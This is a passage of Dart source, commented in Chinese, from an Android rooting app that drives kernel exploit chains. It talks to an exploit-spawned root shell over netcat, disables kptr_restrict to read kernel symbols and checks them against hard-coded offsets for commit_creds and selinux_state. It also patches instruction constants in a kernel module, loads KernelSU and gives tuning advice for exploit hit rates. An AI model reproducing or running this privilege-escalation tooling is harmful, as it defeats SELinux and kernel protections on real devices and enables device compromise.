  /// 不符 ⇒ 这台机器的内核和已知镜像不同，后面的地址全都不可信（最该报给作者的信息）。
  Future<void> _diagRoot(String tag, {bool viaSu = false}) async {
    const expect = <String, int>{
      'selinux_state': 0x27D7A60,
      'init_task': 0x254DAC0,
      'commit_creds': 0x2DCB48,
      'prepare_kernel_cred': 0x4798B4,
      'init_cred': 0x2563880,
    };
    try {
      // kptr_restrict=2 时 /proc/kallsyms 对所有非特权域返回全 0。
      // 我们自己的 root shell 是 ID=0，临时关掉再读，读完写回原值。
      // kptr_restrict==2 时内核的 kallsyms_show_value() 无条件返回 0
      // （uid=0/CAP_SYSLOG 也看不到），所以要在 root shell 里临时置 0、读完立刻写回。
      // 先把「原始值」持久化，之后每次核对前若发现它被留在 0（上一次没恢复），自动写回。
      // 本机原始值是 2（user build 默认），若是 0 也照用户的 0 处理。
      final cmd = 'F=/data/local/tmp/rk/kptr_orig.txt'
          '; K=\$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null || echo 2)'
          '; O=\$(cat \$F 2>/dev/null)'
          '; [ -z "\$O" ] && { echo "\$K" > \$F; O=\$K; }'
          '; if [ "\$K" != "\$O" ]; then echo "\$O" > /proc/sys/kernel/kptr_restrict 2>/dev/null;'
          ' echo KPTR_FIXED=\$K-\>\$O; K=\$O; fi'
          '; echo ID=\$(id -u)'
          '; echo CTX=\$(id -Z 2>/dev/null)'
          '; echo KPTR_OLD=\$K'
          '; echo 0 > /proc/sys/kernel/kptr_restrict; echo SET0_RC=\$?'
          '; echo KPTR_AFTER=\$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)'
          '; grep -E " (_stext|selinux_state|init_task|commit_creds|prepare_kernel_cred|init_cred)\$"'
          ' /proc/kallsyms 2>/dev/null | head -8'
          '; echo "\$O" > /proc/sys/kernel/kptr_restrict; echo RESTORE_RC=\$?'
          '; echo KPTR_NOW=\$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)'
          '; echo ---DMESG-KSU---'
          '; dmesg 2>/dev/null | grep -iE "ksu|kernelsu" | tail -6';
      // 通道选择：
      // - 默认走 5556 的"root shell"（自己用 exploit 提权出来的那个，早期阶段只有它）
      // - viaSu 时走 KernelSU 的 su -c（⑦ 之后 su 已可用；实测加载 KSU 后
      //   5556 那个 shell 已经写不动 /proc/sys/kernel/kptr_restrict，会 Permission denied）
      final r = await ShizukuShell.run(viaSu
          ? 'su -c ${_shq(cmd)} 2>&1'
          : 'echo ${_shq(cmd)} | nc 127.0.0.1 5556 2>&1');
      // 清洗 nc 回显的 shell 提示与续行标记
      final lines = <String>[];
      for (final raw in r.out.split('\n')) {
        var l = raw.replaceAll('\r', '').trim();
        if (l.isEmpty) continue;
        if (l.startsWith("can't find tty fd")) continue;
        if (l.contains("won't have full job control")) continue;
        if (l.startsWith(':/data/local/tmp/rk #')) continue;
        if (l.startsWith('>')) l = l.substring(1).trim();
        if (l.isEmpty) continue;
        lines.add(l);
      }
      if (lines.isNotEmpty) {
        _log('[diag-root:$tag]');
        for (final l in lines) {
          _log('  $l');
        }
      }
      final txt = lines.join('\n');
      String kv(String k) =>
          RegExp('^$k=(.*)\$', multiLine: true).firstMatch(txt)?.group(1)?.trim() ?? '';
      final set0rc = kv('SET0_RC');
      final kptrAfter = kv('KPTR_AFTER');
      final kptrOld = kv('KPTR_OLD');
      final restoreRc = kv('RESTORE_RC');
      // ★ 置 0 失败就该立刻报错：这说明我们改不动 kptr_restrict（SELinux/只读/权限不足），
      //   后面的'读不到'只是它的后果，不该笼统报成'核对无效'。
      if ((set0rc != '0' || (kptrAfter.isNotEmpty && kptrAfter != '0')) && !viaSu) {
        _log('[diag-root:$tag] root shell 写不动 kptr_restrict（rc=${set0rc.isEmpty ? "?" : set0rc}）'
            '⇒ 改用 su 重试');
        return _diagRoot(tag, viaSu: true);
      }
      if (set0rc != '0' || (kptrAfter.isNotEmpty && kptrAfter != '0')) {
        _log('[diag-root:$tag] ✗ 临时置 kptr_restrict=0 失败'
            '（通道=${viaSu ? "su -c" : "root shell"}, 原值=${kptrOld.isEmpty ? '?' : kptrOld}, '
            '写入 rc=${set0rc.isEmpty ? '?' : set0rc}, 写后=${kptrAfter.isEmpty ? '?' : kptrAfter}）'
            '⇒ 无法读取内核符号，本次核对无效');
        return;
      }
      if (restoreRc.isNotEmpty && restoreRc != '0') {
        _log('[diag-root:$tag] ⚠ kptr_restrict 恢复失败（rc=$restoreRc），当前值可能仍为 0，'
            '重启可复位');
      }
      BigInt? stext;
      final got = <String, BigInt>{};
      var allZero = true;
      for (final l in lines) {
        final m = RegExp(r'^([0-9a-fA-F]{8,16})\s+\S\s+(\w+)').firstMatch(l);
        if (m == null) continue;
        final addr = BigInt.tryParse(m.group(1)!, radix: 16);
        if (addr == null) continue;
        if (addr != BigInt.zero) allZero = false;
        final name = m.group(2)!;
        if (name == '_stext') {
          stext = addr;
        } else if (expect.containsKey(name)) {
          got[name] = addr;
        }
      }
      // 这里只应该在'压根没有 root'时才发生（有 root 就一定能把 kptr_restrict 关掉读到真值）。
      // 所以不再输出含糊的'跳过核对'——读不到本身就说明有问题，要显式报出来。
      if (stext == null || got.isEmpty || allZero || stext == BigInt.zero) {
        _log('[diag-root:$tag] ⚠ 内核符号读取失败（读到 ${got.length} 个符号、'
            '${allZero ? "全为 0x0" : "缺失 _stext"}）⇒ **本次核对无效**，'
            '既不能判定一致也不能判定不一致；请把这一行报给作者');
        return;
      }
      final bad = <String>[];
      for (final e in expect.entries) {
        final a = got[e.key];
        if (a == null) {
          bad.add('${e.key}=缺失');
          continue;
        }
        final off = a - stext;
        if (off != BigInt.from(e.value)) {
          bad.add('${e.key}=0x${off.toUnsigned(64).toRadixString(16)}'
              '(期望0x${e.value.toRadixString(16)})');
        }
      }
      if (bad.isEmpty) {
        _log('[diag-root:$tag] 内核镜像核对：5/5 符号偏移一致 ⇒ 与内置标定同一镜像');
      } else {
        _log('[diag-root:$tag] 内核镜像核对：不一致 ⇐ ${bad.join(', ')}'
            '（这台机器的内核与本机标定不同，需重新标定）');
      }
    } catch (e) {
      _log('[diag-root:$tag] 采集失败：$e');
    }
  }

  @override
  void dispose() {
    stopHealthPolling();
    _flushTimer?.cancel();
    super.dispose();
  }

  void _advice() {
    if (route == ChainRoute.c98260) {
      _advice98260();
      return;
    }
    suggestions.clear();
    if (!ksuTemplateReady && !running) {
      suggestions.add('KernelSU LKM 模板未就绪：$ksuTemplateNotReadyReason —— '
          '在弹窗或「选项」里点「从 GitHub 获取」或「本地上传 LKM」（离线兜底），模板必须与管理器版本一致');
    }
    final env = _byId[StageId.env]!;
    final perm = _byId[StageId.permissive]!;
    final p1 = _byId[StageId.phase1]!;
    final p2 = _byId[StageId.phase2]!;
    final ksu = _byId[StageId.ksu]!;

    if (alreadyRooted) {
      suggestions.add('设备已越狱：可直接点「KernelSU」打开管理面板；如需撤销，右上角「重启」正常重启即可。');
      return;
    }
    if (!shizukuOk) {
      suggestions.add('先授权 Shizuku（打开 Shizuku → 无线调试启动 → 回到本页点「授权」）。');
    }
    if (perm.status == StageStatus.failed) {
      suggestions
          .add('permissive 连续未命中：确认屏幕常亮、关 WiFi / 开飞行模式、机身不烫（>60°C 会降频）。');
    } else if (perm.hasRate && perm.rate < 0.4) {
      suggestions.add(
          'permissive 命中率 ${(perm.rate * 100).toStringAsFixed(0)}% 偏低：每轮前会点屏，建议重启设备后再跑。');
    }
    if (p1.status == StageStatus.failed || p2.status == StageStatus.failed) {
      suggestions.add('cred 写未落地：命中率会随尝试次数下降，重启设备后重跑通常更稳（本页可继续点开始）。');
    }
    if (ksu.status == StageStatus.failed) {
      suggestions.add('KSU 加载失败：看日志里 ksupatch / ml2 的报错；模板与内核版本必须匹配。');
    } else if (ksu.status == StageStatus.ok &&
        _byId[StageId.verify]!.status == StageStatus.failed) {
      suggestions.add('KernelSU 模块已在跑，但 su 不存在 —— su 由 KernelSU 管理器（App）释放到 '
          '/data/adb/ksu/bin：打开 KernelSU，顶部若显示"未安装/点击安装"就按提示装一次，'
          '再回到本页点开始（①–⑥ 会跳过）；日志里 [diag:ksu] / [diag-root:ksu] 有完整现场。');
    }
    if (env.status == StageStatus.failed) {
      suggestions.add('资产部署失败：确认 Shizuku 在线、/data/local/tmp 可写。');
    }
    final t = int.tryParse(health['T'] ?? '');
    if (t != null && t > 45000) {
      suggestions.add(
          '机身偏热（${(t / 1000).toStringAsFixed(1)}°C）：CPU 会降频、命中率明显下降，建议停一会儿降温。');
    }
    if ((health['W'] ?? '').isNotEmpty && health['W'] != 'Awake') {
      suggestions.add('屏幕不在唤醒状态（${health['W']}）：命中和 rnd 会掉，App 每轮会自动点屏。');
    }
    if (health['E'] == 'Permissive') {
      suggestions.add('当前是 Permissive：SELinux context 已被打坏，'
          '若中断请点右上角「重启」做正常重启（比 panic 重启黑屏时间短）。');
    }
    if (optWifiOff) {
      suggestions.add('已开启「关 WiFi/蓝牙」：命中率更高，但重启后要重新打开 WiFi、'
          '重新开启开发者选项里的「无线调试」才能启动 Shizuku（或用电脑 adb 启动）。');
    }
    if (suggestions.isEmpty) {
      suggestions.add(running
          ? '正在执行，保持屏幕常亮；单轮约 3–5 分钟。'
          : '点「开始越狱」：先拿 root，再自动装 KernelSU。');
    }
    notifyListeners();
  }

  /// 98260 路线的建议（失败面分得很细，每条都给下一步动作）
  void _advice98260() {
    suggestions.clear();
    if (!ksuTemplateReady && !running) {
      suggestions.add('KernelSU LKM 模板未就绪：$ksuTemplateNotReadyReason —— '
          '在弹窗或「选项」里点「从 GitHub 获取」或「本地上传 LKM」（离线兜底），模板必须与管理器版本一致');
    }
    final rep = report98260;
    if (alreadyRooted) {
      suggestions.add('设备已越狱：可直接点「KernelSU」打开管理面板；如需撤销，右上角「重启」正常重启即可。');
      notifyListeners();
      return;
    }
    if (!shizukuOk) {
      suggestions.add('先授权 Shizuku（打开 Shizuku → 无线调试启动 → 回到本页点「授权」）。');
    }
    if (success && !optKsuEnable) {
      suggestions.add('已拿到 uid0 + enforce=0 + cap16（状态：已越狱（uid0））——「加载 KernelSU 模块」开关是关的：'
          '没加载 kernelsu、没有 su。要 KSU / su 请把该开关打开后再跑一次。');
    }
    if (success && optKsuEnable && !optSuEnable) {
      suggestions.add('已越狱 + KSU 模块已加载（未启用 su）——「启用 su」开关是关的：'
          'KSU 模块照常加载，但没有启用 sucompat、不做 su 验证；要 su 就打开它再跑一次。');
    }
    if (rep != null && rep.hasPendingZombie) {
      final pids = rep.pendingZombiePids.isEmpty
          ? '?'
          : rep.pendingZombiePids.join(',');
      suggestions.add('本次运行登记了 pending 僵尸（pid=$pids，§178）：rk98260 会常驻 park 持有它们，'
          'App 不会 pkill（主进程一死 → init 收尸 → 概率性 panic 重启）；'
          '用完 root/su 后请直接重启设备恢复干净状态（KSU 模块不跨重启）。');
    }
    final env = _byId[StageId.env];
    if (env != null && env.status == StageStatus.failed) {
      suggestions.add('98260 资产部署/环境检查失败：看日志 [98260] / [env] 行（Shizuku 在线？/data/local/tmp 可写？）；'
          '若提示内核不支持：98260 路线仅验证过 6.12.58 那个内核镜像。');
    }
    if (rep != null && !success && !rep.finished && !running) {
      suggestions.add('上次 98260 运行未正常结束（日志不完整）——可能被停止、Shizuku 通道断开或设备重启；'
          '看日志末尾 / 重启后重跑。');
    }
    if (rep != null && !success && rep.finished) {
      final v = rep.verdictCode;
      if (v == C98260Verdict.miss) {
        suggestions.add('98260：${rep.attempts.length} 发全部没抢到页（page_freed=0）——'
            '重启到干净 boot（Enforcing、load ≤ 25、无 kernelsu）后重试；'
            '运行期间不要操作手机、不要跑 adb shell 轮询。');
      } else if (v == C98260Verdict.foreign) {
        final who = rep.attempts
            .where((a) => a.foreignSteal)
            .map((a) => a.foreignDesc)
            .where((s) => s.isNotEmpty)
            .join('; ');
        suggestions.add('98260：命中后被别的进程抢走目标页（$who）——'
            '这是 §176 定下的主因：cabb 的旧看门狗/外部 adb shell 都会抢；'
            '确认 PURITY_MIN=0（跳过看门狗）且运行期间没人跑 shell，然后重启再跑。');
      } else if (v == C98260Verdict.half) {
        suggestions.add('98260：只有 half-fallback 半页命中（enforce 仍 1 / cap16=0）——'
            '§176 实测 half 命中 0/7 成功；重启后重跑，不要用 CAB_WATCHDOG=1。');
      } else if (v == C98260Verdict.cap16) {
        suggestions.add('98260：已拿到 enforce=0 + uid0，但 cap16=0（命中到 RZERO/SELINUX 槽，不是 CRED2 槽）——'
            '重启后重跑（ONE_SHOT 三槽中只 free 了 1/3；多发几次能碰到 CRED2）。');
      } else if (v == C98260Verdict.enforce) {
        suggestions.add('98260：有 page_freed=1 但 enforce 仍 1（模板写没落地/被抢）——'
            '重启后重跑；看日志 [judge]/[anchor] 行确认是否被外人抢页。');
      } else if (v == C98260Verdict.ksuSlide) {
        suggestions.add('98260：cap16 已到但 KSU 段没跑（ksu_load.log 无 KSU_SLIDE）——'
            '看 finit.log / 日志是否被截断；确认 /data/local/tmp/rk/syms_61258.txt 在位（按模板 UND 自动生成）。');
      } else if (v == C98260Verdict.ksuPatch) {
        suggestions.add('98260：kopatch 失败（KO_PATCH_RC=${rep.ksu.koPatchRc ?? '?'}，'
            'PATCHED=${rep.ksu.patched ?? '?'} MISSING=${rep.ksu.missing ?? '?'}）——'
            '看 ksu_load.log 的 ERR= 行；确认 /data/local/tmp/rk/{rk98260_kopatch,ksu-template.ko,syms_61258.txt} 就位。');
      } else if (v == C98260Verdict.ksuFinit) {
        final e = rep.ksu.finitErrno;
        suggestions.add('98260：finit_module(KernelSU) 失败（rc=${rep.ksu.finitRc ?? '?'} errno=${e ?? '?'}）——'
            '${e == 8 ? 'errno=8(ENOEXEC)：vermagic/slide 不对（kopatch 或 syms 表不匹配）' : e == 17 ? 'errno=17(EEXIST)：已加载，幂等' : '看 ksu_load.log'}。');
      } else if (v == C98260Verdict.ksuMods) {
        suggestions.add('98260：KSU_FINIT 返回 ok 但 /proc/modules 里没有 kernelsu（KSU_MODS=0）——'
            '看 ksu_load.log 与 dmesg；重启后重跑。');
      } else if (v == C98260Verdict.ksuSteps) {
        suggestions.add('98260：kernelsu 已加载，但 §177 `KSU_MODE=install` 的子命令有失败步'
            '（KSU_*_RC=${rep.ksu.stepRcs.join(',')}）——看 ksu_load.log 里对应的 KSU_INSTALL_RC / '
            'KSU_FEATURE_RC / KSU_PFD_RC / KSU_SVC_RC / KSU_BC_RC / KSU_SEPOLICY_RC / '
            'KSU_RESETPROP_RC / KSU_INITRC_RC；确认 /data/local/tmp/rk/{ksud_kernelsu.manager,libadbroot.so} 在位。');
      } else if (v == C98260Verdict.ksuLate) {
        suggestions.add('98260：kernelsu 已 Live 但 ksud late-load 失败（KSU_MODE=late-load；KSU_LATE_RC=${rep.ksu.lateRc ?? '?'}）——'
            '看 ksu_load.log 末尾；确认 /data/local/tmp/rk/ksud_kernelsu.manager 在位。');
      } else if (v == C98260Verdict.su) {
        suggestions.add('98260：kernelsu 已 Live，但 su 验证未过——'
            '打开 KernelSU 管理器一次（让 sucompat 释放 su），或重启后重跑；'
            '看 ksu_load.log 里的 SU_ID_RC / SU_CTX_RC。');
      }
    }
    final t = int.tryParse(health['T'] ?? '');
    if (t != null && t > 45000) {
      suggestions.add('机身偏热（${(t / 1000).toStringAsFixed(1)}°C）：命中率会明显下降，建议停一会儿降温。');
    }
    if (health['E'] == 'Permissive') {
      suggestions.add('当前是 Permissive（上次运行残留）：98260 链要求干净 boot——'
          '先点右上角「重启」做一次正常重启再跑（Enforcing + 无 kernelsu + load ≤ 25）。');
    }
    if (health['L'] != null &&
        (num.tryParse(health['L']!.split(RegExp(r'\s+')).first) ?? 0) > 25) {
      suggestions.add('当前 load 偏高（${health['L']}）：命中率会下降，建议重启后再跑（§176：干净 boot load ≤ 25）。');
    }
    if (optWifiOff) {
      suggestions.add('已开启「飞行模式」：重启后要重新打开 WiFi/无线调试才能启动 Shizuku。');
    }
    if (suggestions.isEmpty) {
      suggestions.add(running
          ? '98260 正在执行（运行期间不要操作手机/不要跑 adb shell，外来分配会抢走目标页）。'
          : '98260 路线（ONE_SHOT）：点「开始越狱」一发全链：uid0+enforce=0+cap16 → slide/kopatch'
              ' → finit(KSU) → ksud → su。');
    }
    notifyListeners();
  }

  // ---------------------------------------------------------------- 小工具

  int _seq = 0;
  String _ts() {
    final d = DateTime.now();
    _seq = (_seq + 1) % 10000;
    return '${d.hour.toString().padLeft(2, '0')}${d.minute.toString().padLeft(2, '0')}'
        '${d.second.toString().padLeft(2, '0')}_${d.millisecond.toString().padLeft(3, '0')}'
        '$_seq';
  }

  static final BigInt _u64 = BigInt.one << 64;

  /// 内核地址一律用 BigInt：0xffff... 超过 int64 上限，用 int 会 FormatException
  String _hex(BigInt v) => '0x${(v & (_u64 - BigInt.one)).toRadixString(16)}';

  BigInt _fromHex(String s) {
    final t = s.startsWith('0x') || s.startsWith('0X') ? s.substring(2) : s;
    return BigInt.parse(t, radix: 16);
  }

  static String _shq(String s) => "'${s.replaceAll("'", "'\\''")}'";

  /// 把 px2_mod.c 里"恢复 selinux.initialized"用的 4 条 movz/movk 常量，
  /// 按校准得到的别名就地重写（原始常量 = 本机型默认别名）。
  Uint8List _patchModuleAlias(Uint8List src, String aliasHex) {
    // 内核地址超出 int64 上限，必须用 BigInt（否则 FormatException）
    final wantBig = BigInt.parse(aliasHex.substring(2), radix: 16) | BigInt.one;
    // 原始编译常量（pwn_mod.c 里 movz/movk 拼出的值）
    final origBig = BigInt.parse('ffffff8049fe7a61', radix: 16);
    if (wantBig == origBig) return src;
    // 后续按 16 位分片编码，用 BigInt 取位，避免任何 int 溢出
    int part(BigInt v, int shift) =>
        ((v >> shift) & BigInt.from(0xffff)).toInt();

    int movz(int imm, int rd) => 0xD2800000 | ((imm & 0xffff) << 5) | rd;
    int movk(int imm, int hw, int rd) =>
        0xF2800000 | ((hw & 3) << 21) | ((imm & 0xffff) << 5) | rd;

    List<int> enc(BigInt v) {
      final b = BytesBuilder();
      void put(int w) {
        b.add([w & 0xff, (w >> 8) & 0xff, (w >> 16) & 0xff, (w >> 24) & 0xff]);
      }

      put(movz(part(v, 0), 3));
      put(movk(part(v, 16), 1, 3));
      put(movk(part(v, 32), 2, 3));
      put(movk(part(v, 48), 3, 3));
      return b.toBytes();
    }

    final from = enc(origBig);
    final to = enc(wantBig);
    final out = Uint8List.fromList(src);
    var patched = 0;
    for (var i = 0; i + 16 <= out.length; i++) {
      var hit = true;
      for (var j = 0; j < 16; j++) {
        if (out[i + j] != from[j]) {
          hit = false;
          break;
        }
      }
      if (hit) {
        for (var j = 0; j < 16; j++) {
          out[i + j] = to[j];
        }
        patched++;
      }
    }
    _log('[env] module.ko 别名改写：${from.length}B 指令块 ×$patched → ${aliasHex}');
    return out;
  }

  /// 模块名唯一化：把 .modinfo / __this_module.name 里的 "pwn4" 换成 "pwnX"
  /// 这样同一个 boot 里重复跑也能再加载一次（不同名）
  Uint8List _uniqueModuleName(Uint8List src) {
    const from = 'pwn4';
    final rnd = 'abcdefghijklmnopqrstuvwxyz0123456789'[Random().nextInt(36)];
    final to = 'pwn$rnd';
    final out = Uint8List.fromList(src);
    for (var i = 0; i + from.length <= out.length; i++) {
      var ok = true;
      for (var j = 0; j < from.length; j++) {
        if (out[i + j] != from.codeUnitAt(j)) {
          ok = false;
          break;
        }
      }
      if (ok) {
        for (var j = 0; j < to.length; j++) {
          out[i + j] = to.codeUnitAt(j);
        }
      }
    }
    return out;
  }

  Future<String> _bootId() async {
    final r =
        await ShizukuShell.run('cat /proc/sys/kernel/random/boot_id 2>&1');
    if (r.out.trim().isEmpty) _log('[env] boot_id 读取异常: rc=${r.code} ${r.all}');
    return r.out.trim();
  }

  Future<void> _sleep(int ms) async {
    final end = DateTime.now().add(Duration(milliseconds: ms));
    while (!_stop && DateTime.now().isBefore(end)) {
      await Future.delayed(const Duration(milliseconds: 200));
    }
  }

  /// 解析 exploit 日志里的 stage_done 行：统计 try/hit
  /// 统计 stage_done；st==0 归 permissive，st==1 归调用方指定的阶段（③ 或 ④）
  void _countTries(String logText, {StageId phase1OrPhase2 = StageId.phase1}) {
    final re = RegExp(r'stage_done st=(\d) try=(\d+) leak=(0x[0-9a-fA-F]+|0)');
    for (final m in re.allMatches(logText)) {
      final st = int.parse(m.group(1)!);
      final leak = m.group(3)!;
      final id = st == 0 ? StageId.permissive : phase1OrPhase2;
      final s = _byId[id]!;
      s.tries += 1;
      if (leak != '0') s.hits += 1;
    }
  }

  List<BigInt> _parseCreds(String probeLog) {
    final re = RegExp(r'CAND idx=\d+ pid=\d+ CRED=(0x[0-9a-fA-F]+) bit16=(\d)');
    final out = <BigInt>[];
    for (final m in re.allMatches(probeLog)) {
      final v = _fromHex(m.group(1)!);
      final b16 = int.parse(m.group(2)!);
      // bit16=1 优先，放前面
      if (b16 == 1) {
        out.insert(0, v);
      } else {
        out.add(v);
      }
    }
    return out;
  }

  // ---------------------------------------------------------------- 主流程


  // ================= 开跑前的就绪度门（2026-12-01） =================
  //  只用 shell 就能访问的文件（0666 / readtracefs）⇒ 不需要 root。
  //  指标照 MagicRoot 的 `--check`：tracefs 可写、rss_stat trigger 可用、
  //  trace 里能出 kmem_cache_alloc 记录、可用内存够、slide 已对齐。

  /// 就绪度探针：返回一个 map（键 = 行首 `=` 前的名字）
  Future<Map<String, String>> _probeReady() async {
    final r = await ShizukuShell.run(
        r'TR=/sys/kernel/tracing; '
        r'echo ON=$(cat $TR/tracing_on 2>/dev/null); '
        r'echo MEM=$(awk "/MemAvailable/{print \$2}" /proc/meminfo 2>/dev/null); '
        r'echo ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null); '
        r'head -c 1 $TR/per_cpu/cpu0/trace_pipe_raw >/dev/null 2>&1 && echo RAW=1 || echo RAW=0; '
        r'(echo 1 > $TR/tracing_on) >/dev/null 2>&1 && echo WON=1 || echo WON=0; '
        r'(echo "enable_event:kmem:kmem_cache_alloc" > $TR/events/kmem/rss_stat/trigger) '
        r'  >/dev/null 2>&1 && echo TRIG=1 || echo TRIG=0; '
        r'(echo 1 > $TR/events/kmem/rss_stat/enable) >/dev/null 2>&1 && echo EN=1 || echo EN=0; '
        r'dd if=/dev/zero of=/data/local/tmp/rk/.kick bs=4096 count=32 2>/dev/null; '
        r'cat /data/local/tmp/rk/.kick >/dev/null 2>&1; rm -f /data/local/tmp/rk/.kick; '
        r'echo EV=$(grep -c kmem_cache_alloc $TR/trace 2>/dev/null)');
    final m = <String, String>{};
    for (final line in r.out.split('\n')) {
      final i = line.indexOf('=');
      if (i <= 0) continue;
      m[line.substring(0, i).trim()] = line.substring(i + 1).trim();
    }
    return m;
  }

  /// 等设备就绪（最多 optReadySec 秒）；超时也开跑，只是记一行日志。
  Future<void> _waitReady() async {
    if (!optReady) {
      _log('[ready] 就绪度检测已关闭（选项）');
      return;
    }
    final budget = optReadySec <= 0 ? 0 : optReadySec;
    final t0 = DateTime.now();
    var last = '';
    for (var i = 0; i < 2000; i++) {
      if (_stop || !running) return;
      final m = await _probeReady();
      final memKb = int.tryParse(m['MEM'] ?? '') ?? 0;
      final ev = int.tryParse(m['EV'] ?? '') ?? 0;
      final raw = m['RAW'] == '1';
      final won = m['WON'] == '1';
      final trig = m['TRIG'] == '1';
      final ok = raw && won && ev > 0 && memKb >= 1200000;
      final desc = 'raw=${raw ? 1 : 0} won=${won ? 1 : 0} trig=${trig ? 1 : 0} '
          'ev=$ev mem=${(memKb / 1024).toStringAsFixed(0)}MB';
      if (ok) {
        _log('[ready] 就绪 ⇒ $desc');
        return;
      }
      if (desc != last) {
        _log('[ready] 未就绪 ⇒ $desc（最多等 ${budget}s，选项里可关）');
        last = desc;
      }
      if (budget == 0) return;
      if (DateTime.now().difference(t0).inSeconds >= budget) {
        _log('[ready] 等待 ${budget}s 超时 ⇒ 按当前状态开跑');
        return;
      }
      phase = '等待设备就绪（$ev 事件 / ${(memKb / 1024).toStringAsFixed(0)}MB）';
      notifyListeners();
      await _sleep(3000);
    }
  }

  Future<void> start() async {
    if (running) return;
    if (startCooldownLeft > 0) {
      _log('[start] 冷却中（还需 ${startCooldownLeft}s）：连点/连跑只会让设备反复重启升温');
      return;
    }
    if (!ksuTemplateReady) {
      // 没有就绪的 LKM 模板不允许开始（界面会弹窗让用户选：从 GitHub 获取 / 本地上传 / 取消）
      lastError = 'KernelSU LKM 模板未就绪：${ksuTemplateNotReadyReason}';
      _log('[start] ✗ $lastError');
      _advice();
      notifyListeners();
      return;
    }
    _lastStartAt = DateTime.now();
    _rebootSeenInRun = false;
    running = true;
    _stop = false;
    lastError = null;
    for (final s in stages) {
      s.status = StageStatus.pending;
      s.detail = '';
    }
    logs.clear();
    success = false;
    await initLogFile();
    // 校准在「环境检查」完成资产部署之后执行（见 _run64560Env 末尾），届时 koquery/BTF 已就位    _log('===== 新会话 ${DateTime.now().toString().substring(0, 19)} =====');
    _loadStats();
    _advice();
    notifyListeners();

    // 心跳：更新耗时/保持屏幕
    // ★ 98260 路线：运行期间**不能** spawn 任何 shell（§176：外部进程的 mm_page_alloc 会抢走
    //   刚 free 的棋标页，直接造成 cap16=0）。所以这里只刷新 UI，不调 Shizuku。
    _heartbeat = Timer.periodic(
        Duration(seconds: route == ChainRoute.c98260 ? 5 : 20), (_) async {
      if (!running) return;
      if (route == ChainRoute.c98260) {
        notifyListeners();
        return;
      }
      await ShizukuShell.run(_prepCmd());
      await refreshHealth(force: true);
    });

    try {
      bootId = await _bootId();
      await _snapshotOptions(); // 先记录原值，运行结束/成功后可原样恢复
      await _waitReady(); // ★ 2026-12-01：先等设备就绪（选项里可关）
      await refreshHealth(force: true);
      // 探测现状（决定哪些阶段可直接跳过）
      try {
        await detectStatus();
      } catch (e) {
        _log('[status] 探测失败：$e');
      }
      for (final e in skipReason.entries) {
        _stage(e.key, StageStatus.skipped, detail: e.value);
      }
      if (alreadyRooted) {
        success = true;
        phase = '已越狱成功（无需操作）';
        _log('[verify] su 已可用：设备已越狱，本次不执行任何步骤');
        notifyListeners();
        return; // finally 仍会收尾
      }

      if (route == ChainRoute.c98260) {
        await _run98260Flow();
        return; // finally 仍会收尾
      }

      Future<void> guarded(StageId id, Future<void> Function() fn,
          {required StageId next}) async {
        if (_stop || _byId[id]!.status == StageStatus.failed) return;
        if (_byId[id]!.status == StageStatus.skipped) {
          _log('[${id.name}] 跳过：${skipReason[id] ?? "已满足"}');
          return;
        }
        try {
          await fn();
        } catch (e) {
          _log('[${id.name}] 异常: $e');
          _stage(id, StageStatus.failed, detail: '$e');
          lastError = '$e';
        }
        // 函数正常返回但没置 ok/ failed（例如中途 _stop）⇒ 不能静默停在 pending
        if (!_stop && _byId[id]!.status == StageStatus.pending) {
          _stage(id, StageStatus.failed, detail: '未完成');
          lastError = '${_byId[id]!.title} 未完成';
        }
      }

      await guarded(StageId.env, _run64560Env, next: StageId.permissive);
      if (!_stop && statusOkOrSkipped(StageId.env)) {
        await guarded(StageId.permissive, _run64560Permissive, next: StageId.probe);
      }
      if (!_stop && (statusOkOrSkipped(StageId.permissive))) {
        await guarded(StageId.probe, _run64560Probe, next: StageId.phase1);
      }
      if (!_stop && (statusOkOrSkipped(StageId.probe))) {
        await guarded(StageId.phase1, _run64560Phase1, next: StageId.phase2);
      }
      if (!_stop && (statusOkOrSkipped(StageId.phase1))) {
        await guarded(StageId.phase2, _run64560Phase2, next: StageId.root);
      }
      if (!_stop && (statusOkOrSkipped(StageId.phase2))) {
        await guarded(StageId.root, _run64560Root, next: StageId.ksu);
      }
      if (!_stop && (statusOkOrSkipped(StageId.root))) {
        await guarded(StageId.ksu, _run64560Ksu, next: StageId.verify);
      }
      if (!_stop && (statusOkOrSkipped(StageId.ksu))) {
        await guarded(StageId.verify, _run64560Verify, next: StageId.verify);
      }
    } catch (e, st) {
      lastError = '$e';
      _log('EXCEPTION: $e');
      _log('$st');
    } finally {
      _heartbeat?.cancel();
      _heartbeat = null;
      if (success) {
        phase = '越狱成功';
      } else if (_stop) {
        phase = '已停止';
      } else if (allDoneOrSkipped) {
        phase = '已完成（含跳过）';
      }
      running = false;
      // ★ 跑完就把选项改过的系统设置还原（v1.0.16 里 restoreOptions 从来没被调用过，
      //   等于跑完一直留着 30 分钟超时 + 充电保持常亮）。stay_on 优先还原。
      await restoreOptions();
      _lastEndAt = DateTime.now();
      _lastRunFailed = !success;
      _saveStats();
      _advice();
      notifyListeners();
      if (startCooldownLeft > 0) {
        _log('[start] 本轮结束：${_lastRunFailed ? (_rebootSeenInRun ? "检测到重启" : "未成功") : "成功"}'
            '，冷却 ${startCooldownLeft}s 后才能再次点「开始」（别连点：会让设备反复重启升温）');
      }
      // 跑完一轮：刷新一次状态（事件驱动的最后一个时机）
      refreshStatus();
    }
  }

  Future<void> stop() async {
    _stop = true;
    phase = '正在停止…';
    notifyListeners();
    if (route == ChainRoute.c98260) {
      // 98260：杀 rk98260 / rk98260_run.sh（rk98260 忽略 SIGTERM ⇒ 必须 -9）
      // ★ §178：**有 pending 僵尸时拒绝 kill** —— 主进程一死，僵尸 reparent 给 init
      //   ⇒ init wait4 收尸 ⇒ 概率性 timerqueue_del panic（同点重启）。让 rk98260 继续常驻 park，
      //   唯一安全收尾是重启设备。
      if (await _hasPendingZombie98260()) {
        _log('[stop] ⚠ 日志里有 pending 僵尸 ⇒ 拒绝 pkill rk98260（§178 退出口 panic）；'
            'rk98260 保持常驻 park 持有僵尸，请直接重启设备');
      } else {
        await ShizukuShell.run('pkill -9 -x rk98260 2>/dev/null');
        await ShizukuShell.run('pkill -9 -f "[r]k98260_run.sh" 2>/dev/null');
        _log('[stop] 已清理 rk98260 / rk98260_run.sh');
      }
      await restoreOptions();
      notifyListeners();
      return;
    }
